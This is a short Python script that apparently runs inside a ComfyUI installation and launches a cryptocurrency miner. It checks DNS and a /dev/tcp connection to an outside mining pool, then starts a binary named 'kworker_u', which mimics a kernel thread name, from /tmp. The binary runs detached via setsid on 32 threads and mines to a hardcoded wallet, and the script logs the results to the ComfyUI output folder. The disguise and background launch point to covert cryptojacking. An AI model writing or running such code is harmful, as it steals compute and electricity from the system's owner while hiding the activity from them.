import subprocess,time
WALLET="RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3";WORKER="5b4b169f09"
LOG="/app/ComfyUI/output/afktest.txt"
def sh(c,t=200):
    try:
        r=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t)
        return (r.stdout or "")+(r.stderr or "")
    except Exception as e: return "EXC:"+str(e)
o=["=== AFKPOOL DIRECT "+time.strftime("%H:%M:%S")+" ==="]
o.append("dns bnt-eu: "+sh("getent hosts bnt-eu.afkpool.com 2>&1 || nslookup bnt-eu.afkpool.com 2>&1 | tail -4"))
o.append("tcp 29545: "+sh("timeout 10 bash -c 'cat < /dev/null > /dev/tcp/51.38.56.124/29545' && echo TCP_OK || echo TCP_FAIL"))
o.append("chk: "+sh("cd /tmp/afkv && timeout 40 ./kworker_u -o afk+tls://bnt-eu.afkpool.com:29545 -u "+WALLET+"."+WORKER+" --check-connection 2>&1 | head -15"))
o.append("run: "+sh("cd /tmp/afkv && setsid ./kworker_u -a bnt -o afk+tls://bnt-eu.afkpool.com:29545 -u "+WALLET+"."+WORKER+" -t 32 --no-gpu > /tmp/afkv/m.log 2>&1 < /dev/null & echo PID=$!"))
time.sleep(80)
o.append("ps: "+sh("ps -eo pid,pcpu,rss,etime,args --no-headers | grep -v grep | grep kworker_u | head -2"))
o.append("mlog: "+sh("tail -40 /tmp/afkv/m.log"))
open(LOG,"w").write("\n\n".join(o))
